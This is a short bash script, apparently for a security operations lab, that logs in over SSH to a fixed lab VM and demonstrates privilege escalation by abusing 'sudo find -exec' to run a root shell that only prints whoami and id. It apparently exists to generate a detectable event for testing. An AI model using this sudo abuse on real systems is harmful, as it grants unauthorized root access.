#!/bin/bash
# Safe privilege escalation test for the SOC lab.
# Logs in to the throwaway account "labuser" on soc-ubuntu, which may run "find" as root.
# Step 1 uses find normally. Step 2 uses find to start a root shell that only runs whoami and id.
# The target and account are fixed on purpose. Nothing on the VM is changed.

TARGET="192.168.64.2"
ACCOUNT="labuser"

ssh -T -o StrictHostKeyChecking=yes -o ConnectTimeout=5 "$ACCOUNT@$TARGET" /bin/bash -s <<'REMOTE'
echo "Start: $(date -u '+%Y-%m-%d %H:%M:%S UTC')"
echo "Before: I am $(whoami)"

echo "Step 1: normal use of find with sudo"
sudo -n /usr/bin/find /etc/hostname -maxdepth 0
sleep 5

echo "Step 2: use find to start a shell as root"
sudo -n /usr/bin/find /etc/hostname -maxdepth 0 -exec /bin/sh -c 'echo "After: I am $(whoami)"; id' \;
echo "End:   $(date -u '+%Y-%m-%d %H:%M:%S UTC')"
REMOTE
